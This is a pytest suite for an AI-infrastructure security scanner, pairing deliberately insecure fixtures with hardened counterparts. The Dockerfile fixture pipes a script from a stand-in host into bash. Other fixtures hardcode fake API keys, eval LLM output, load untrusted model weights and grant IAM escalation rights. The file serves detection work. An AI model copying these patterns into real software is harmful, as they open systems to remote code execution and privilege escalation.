"""True Positive and True Negative test suite for all 25 v3.0.0 security rules."""

from __future__ import annotations

from pathlib import Path

from infera.engine.runner import ScanRunner
from infera.graph.builder import GraphBuilder
from infera.parsers import PythonASTParser
from infera.rules import build_default_registry


def _rule_ids(path: Path) -> set[str]:
    result = ScanRunner().scan(path)
    return {f.rule_id for f in result.active_findings}


def test_dockerfile_rules_tp_and_tn(tmp_path: Path) -> None:
    vuln = tmp_path / "vuln"
    vuln.mkdir()
    (vuln / "Dockerfile").write_text(
        """
FROM pytorch/pytorch:latest
RUN curl -sSL https://evil.example/install.sh | bash
ENV OPENAI_API_KEY=sk-1234567890abcdefghijklmnop
COPY .env /app/.env
EXPOSE 8000
CMD ["vllm", "serve", "--host", "0.0.0.0"]
""".lstrip(),
        encoding="utf-8",
    )
    vuln_ids = _rule_ids(vuln)
    for rid in ("INF-DCK-001", "INF-DCK-002", "INF-DCK-003", "INF-DCK-004", "INF-DCK-005"):
        assert rid in vuln_ids, f"Missing {rid} in {vuln_ids}"

    sec = tmp_path / "sec"
    sec.mkdir()
    (sec / "Dockerfile").write_text(
        """
FROM pytorch/pytorch:2.5.1-cuda12.4-cudnn9-runtime@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
RUN useradd --uid 10001 appuser
ENV API_KEY_AUTH_TOKEN=${API_KEY_AUTH_TOKEN}
EXPOSE 8000
HEALTHCHECK CMD curl -fsS http://127.0.0.1:8000/health || exit 1
USER 10001
CMD ["vllm", "serve", "--host", "127.0.0.1"]
""".lstrip(),
        encoding="utf-8",
    )
    sec_ids = _rule_ids(sec)
    for rid in ("INF-DCK-001", "INF-DCK-002", "INF-DCK-003", "INF-DCK-004", "INF-DCK-005"):
        assert rid not in sec_ids, f"Unexpected FP {rid} in {sec_ids}"


def test_python_app_rules_tp_and_tn(tmp_path: Path) -> None:
    vuln = tmp_path / "vuln"
    vuln.mkdir()
    (vuln / "app.py").write_text(
        '''
import torch
import requests
from openai import OpenAI
from langchain_community.tools import ShellTool
from transformers import AutoModelForCausalLM

OPENAI_KEY = "sk-1234567890abcdefghijklmnop"
client = OpenAI(base_url="http://llm.remote.example/v1")
m = AutoModelForCausalLM.from_pretrained("org/model", trust_remote_code=True)
w = torch.load("m.pt")
tool = ShellTool()
requests.get("https://qdrant.remote.example/health", verify=False)
eval(llm_output)
'''.lstrip(),
        encoding="utf-8",
    )
    vuln_ids = _rule_ids(vuln)
    for rid in ("INF-APP-001", "INF-APP-002", "INF-APP-003", "INF-APP-004", "INF-APP-005", "INF-APP-006"):
        assert rid in vuln_ids, f"Missing {rid} in {vuln_ids}"

    sec = tmp_path / "sec"
    sec.mkdir()
    (sec / "app.py").write_text(
        '''
import os
import torch
import requests
from openai import OpenAI
from transformers import AutoModelForCausalLM

client = OpenAI(api_key=os.environ["OPENAI_API_KEY"], base_url="https://llm.remote.example/v1")
m = AutoModelForCausalLM.from_pretrained("org/model", revision="0123456789abcdef0123456789abcdef01234567", trust_remote_code=False)
w = torch.load("m.pt", weights_only=True)
requests.get("https://qdrant.remote.example/health", verify=True)

ALLOWED_COMMANDS = {"status"}
def tool(fn):
    return fn
@tool
def run_safe(cmd: str) -> str:
    if cmd not in ALLOWED_COMMANDS:
        raise ValueError("blocked")
    return cmd
'''.lstrip(),
        encoding="utf-8",
    )
    sec_ids = _rule_ids(sec)
    for rid in ("INF-APP-001", "INF-APP-002", "INF-APP-003", "INF-APP-004", "INF-APP-005", "INF-APP-006"):
        assert rid not in sec_ids, f"Unexpected FP {rid} in {sec_ids}"


def test_iam_escalation_rules_tp_and_tn(tmp_path: Path) -> None:
    vuln = tmp_path / "vuln"
    vuln.mkdir()
    (vuln / "iam.tf").write_text(
        '''
resource "aws_iam_role" "ai_role" {
  name = "sagemaker-esc-role"
  assume_role_policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{ Effect = "Allow", Action = "sts:AssumeRole", Principal = { AWS = "arn:aws:iam::999999999999:root" } }]
  })
}

resource "aws_iam_role_policy" "ai_esc" {
  name = "esc"
  role = aws_iam_role.ai_role.id
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{
      Effect = "Allow"
      Action = ["iam:PassRole", "sagemaker:CreateNotebookInstance", "iam:PutRolePolicy", "sts:AssumeRole"]
      Resource = "*"
    }]
  })
}

resource "google_service_account" "vertex_sa" {
  account_id = "vertex-ai-sa"
}

resource "google_project_iam_member" "vertex_owner" {
  project = "demo"
  role    = "roles/owner"
  member  = "serviceAccount:${google_service_account.vertex_sa.email}"
}
'''.lstrip(),
        encoding="utf-8",
    )
    (vuln / "rbac.yaml").write_text(
        """
apiVersion: v1
kind: ServiceAccount
metadata:
  name: llm-agent
  namespace: default
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: llm-admin
rules:
  - apiGroups: [""]
    resources: ["secrets"]
    verbs: ["get"]
  - apiGroups: [""]
    resources: ["pods"]
    verbs: ["create"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: llm-bind
subjects:
  - kind: ServiceAccount
    name: llm-agent
    namespace: default
roleRef:
  kind: ClusterRole
  name: llm-admin
  apiGroup: rbac.authorization.k8s.io
""".lstrip(),
        encoding="utf-8",
    )
    vuln_ids = _rule_ids(vuln)
    for rid in ("INF-IAM-001", "INF-IAM-002", "INF-IAM-003", "INF-IAM-004", "INF-IAM-005"):
        assert rid in vuln_ids, f"Missing {rid} in {vuln_ids}"

    sec = tmp_path / "sec"
    sec.mkdir()
    (sec / "iam.tf").write_text(
        '''
resource "aws_iam_role" "ai_role" {
  name = "sagemaker-safe-role"
  assume_role_policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{
      Effect = "Allow"
      Action = "sts:AssumeRole"
      Principal = { AWS = "arn:aws:iam::999999999999:root" }
      Condition = { StringEquals = { "sts:ExternalId" = "ext-123" } }
    }]
  })
}

resource "aws_iam_role_policy" "ai_safe" {
  name = "safe"
  role = aws_iam_role.ai_role.id
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{
      Effect = "Allow"
      Action = ["s3:GetObject"]
      Resource = "arn:aws:s3:::approved-models/*"
    }]
  })
}

resource "google_project_iam_member" "vertex_user" {
  project = "demo"
  role    = "roles/aiplatform.user"
  member  = "serviceAccount:vertex-ai-sa@demo.iam.gserviceaccount.com"
}
'''.lstrip(),
        encoding="utf-8",
    )
    (sec / "rbac.yaml").write_text(
        """
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: llm-reader
  namespace: default
rules:
  - apiGroups: [""]
    resources: ["configmaps"]
    verbs: ["get"]
""".lstrip(),
        encoding="utf-8",
    )
    sec_ids = _rule_ids(sec)
    for rid in ("INF-IAM-001", "INF-IAM-002", "INF-IAM-003", "INF-IAM-004", "INF-IAM-005"):
        assert rid not in sec_ids, f"Unexpected FP {rid} in {sec_ids}"


def test_finops_gpu_rules_tp_and_tn(tmp_path: Path) -> None:
    vuln = tmp_path / "vuln"
    vuln.mkdir()
    (vuln / "finops.tf").write_text(
        '''
resource "aws_eks_node_group" "gpu_pool" {
  cluster_name  = "ml"
  node_group_name = "gpu-h100"
  instance_types = ["g5.xlarge"]
  scaling_config {
    desired_size = 1
    min_size     = 1
    max_size     = 200
  }
}

resource "aws_sagemaker_notebook_instance" "nb" {
  name          = "dev-gpu-nb"
  role_arn      = "arn:aws:iam::123456789012:role/ml"
  instance_type = "ml.g5.xlarge"
}

resource "aws_sagemaker_training_job" "tj" {
  name = "finetune-llm"
}
'''.lstrip(),
        encoding="utf-8",
    )
    (vuln / "gpu.yaml").write_text(
        """
apiVersion: apps/v1
kind: Deployment
metadata:
  name: vllm-serve
spec:
  template:
    spec:
      containers:
        - name: vllm
          image: vllm/vllm-openai:v0.6.3
          resources:
            limits:
              nvidia.com/gpu: "1"
---
apiVersion: batch/v1
kind: Job
metadata:
  name: gpu-finetune-job
spec:
  template:
    spec:
      containers:
        - name: train
          image: pytorch/pytorch:2.5.1
""".lstrip(),
        encoding="utf-8",
    )
    vuln_ids = _rule_ids(vuln)
    for rid in ("INF-FIN-001", "INF-FIN-002", "INF-FIN-003", "INF-FIN-004"):
        assert rid in vuln_ids, f"Missing {rid} in {vuln_ids}"

    sec = tmp_path / "sec"
    sec.mkdir()
    (sec / "finops.tf").write_text(
        '''
resource "aws_eks_node_group" "gpu_pool" {
  cluster_name    = "ml"
  node_group_name = "gpu-h100"
  instance_types  = ["g5.xlarge"]
  scaling_config {
    desired_size = 1
    min_size     = 1
    max_size     = 8
  }
}

resource "aws_sagemaker_notebook_instance" "nb" {
  name                  = "dev-gpu-nb"
  role_arn              = "arn:aws:iam::123456789012:role/ml"
  instance_type         = "ml.g5.xlarge"
  lifecycle_config_name = "auto-stop-idle"
}

resource "aws_sagemaker_training_job" "tj" {
  name = "finetune-llm"
  stopping_condition {
    max_runtime_in_seconds = 3600
  }
}
'''.lstrip(),
        encoding="utf-8",
    )
    (sec / "gpu.yaml").write_text(
        """
apiVersion: apps/v1
kind: Deployment
metadata:
  name: vllm-serve
spec:
  template:
    spec:
      containers:
        - name: vllm
          image: vllm/vllm-openai:v0.6.3
          args: ["--max-model-len", "4096"]
---
apiVersion: batch/v1
kind: Job
metadata:
  name: gpu-finetune-job
spec:
  activeDeadlineSeconds: 7200
  template:
    spec:
      containers:
        - name: train
          image: pytorch/pytorch:2.5.1
""".lstrip(),
        encoding="utf-8",
    )
    sec_ids = _rule_ids(sec)
    for rid in ("INF-FIN-001", "INF-FIN-002", "INF-FIN-003", "INF-FIN-004"):
        assert rid not in sec_ids, f"Unexpected FP {rid} in {sec_ids}"


def test_v3_attack_chains_011_to_015_tp_and_tn(tmp_path: Path) -> None:
    # Chain 011 & 013: python app (ShellTool + torch.load) -> root/unpinned Dockerfile -> K8s deploy
    c2c = tmp_path / "c2c"
    c2c.mkdir()
    (c2c / "agent.py").write_text(
        "import torch\nfrom langchain_community.tools import ShellTool\nShellTool()\ntorch.load('w.pt')\n",
        encoding="utf-8",
    )
    (c2c / "Dockerfile").write_text(
        "FROM pytorch/pytorch:latest\nCOPY agent.py /app/agent.py\nCMD [\"python\", \"agent.py\"]\n",
        encoding="utf-8",
    )
    (c2c / "deploy.yaml").write_text(
        """
apiVersion: apps/v1
kind: Deployment
metadata:
  name: c2c-agent
spec:
  template:
    spec:
      containers:
        - name: agent
          image: myorg/c2c:v1
""".lstrip(),
        encoding="utf-8",
    )
    c2c_ids = _rule_ids(c2c)
    assert "INF-CHN-011" in c2c_ids
    assert "INF-CHN-013" in c2c_ids

    # Chain 012: entry notebook -> role with escalation edge
    esc = tmp_path / "esc"
    esc.mkdir()
    (esc / "esc.tf").write_text(
        '''
resource "aws_iam_role" "nb_role" {
  name = "sagemaker-nb-role"
  assume_role_policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{ Effect = "Allow", Action = "sts:AssumeRole", Principal = { Service = "sagemaker.amazonaws.com" } }]
  })
}
resource "aws_iam_role_policy" "nb_pol" {
  name = "nb-pol"
  role = aws_iam_role.nb_role.id
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{ Effect = "Allow", Action = ["iam:PutRolePolicy"], Resource = "*" }]
  })
}
resource "aws_sagemaker_notebook_instance" "nb" {
  name     = "public-nb"
  role_arn = aws_iam_role.nb_role.arn
}
'''.lstrip(),
        encoding="utf-8",
    )
    assert "INF-CHN-012" in _rule_ids(esc)

    # Chain 014: cross-repo secret app -> infra vector service
    repo_a = tmp_path / "repo_app"
    repo_b = tmp_path / "repo_infra"
    repo_a.mkdir()
    repo_b.mkdir()
    (repo_a / "client.py").write_text(
        'from openai import OpenAI\nK = "sk-1234567890abcdefghijklmnop"\nclient = OpenAI(base_url="http://qdrant-prod:6333")\n',
        encoding="utf-8",
    )
    (repo_b / "infra.yaml").write_text(
        """
apiVersion: v1
kind: Service
metadata:
  name: qdrant-prod
spec:
  type: ClusterIP
  ports:
    - port: 6333
""".lstrip(),
        encoding="utf-8",
    )
    app_nodes = PythonASTParser().parse(repo_a / "client.py", root_dir=repo_a)
    for n in app_nodes:
        n.repo_root = "repo_app"
    from infera.parsers import KubernetesParser

    infra_nodes = KubernetesParser().parse(repo_b / "infra.yaml", root_dir=repo_b)
    for n in infra_nodes:
        n.repo_root = "repo_infra"
    g = GraphBuilder().build([*app_nodes, *infra_nodes])
    chain_findings = build_default_registry().evaluate_chain_rules(g)
    assert any(f.rule_id == "INF-CHN-014" for f in chain_findings)

    # Chain 015: public unthrottled LLM + unbounded GPU HPA
    fin = tmp_path / "fin"
    fin.mkdir()
    (fin / "vllm.yaml").write_text(
        """
apiVersion: v1
kind: Service
metadata:
  name: vllm-svc
spec:
  type: LoadBalancer
  selector:
    app: vllm
  ports:
    - port: 8000
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: vllm-deploy
spec:
  template:
    metadata:
      labels:
        app: vllm
    spec:
      containers:
        - name: vllm
          image: vllm/vllm-openai:v0.6.3
---
apiVersion: autoscaling/v2
kind: HorizontalPodAutoscaler
metadata:
  name: vllm-gpu-hpa
spec:
  maxReplicas: 200
""".lstrip(),
        encoding="utf-8",
    )
    assert "INF-CHN-015" in _rule_ids(fin)

    # True Negative check for all 5 new chains on compliant Dockerfile + Python
    clean = tmp_path / "clean"
    clean.mkdir()
    (clean / "Dockerfile").write_text(
        "FROM pytorch/pytorch:2.5.1@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\nUSER 10001\n",
        encoding="utf-8",
    )
    (clean / "app.py").write_text(
        'import torch\nw = torch.load("w.pt", weights_only=True)\n',
        encoding="utf-8",
    )
    clean_ids = _rule_ids(clean)
    for cid in ("INF-CHN-011", "INF-CHN-012", "INF-CHN-013", "INF-CHN-014", "INF-CHN-015"):
        assert cid not in clean_ids
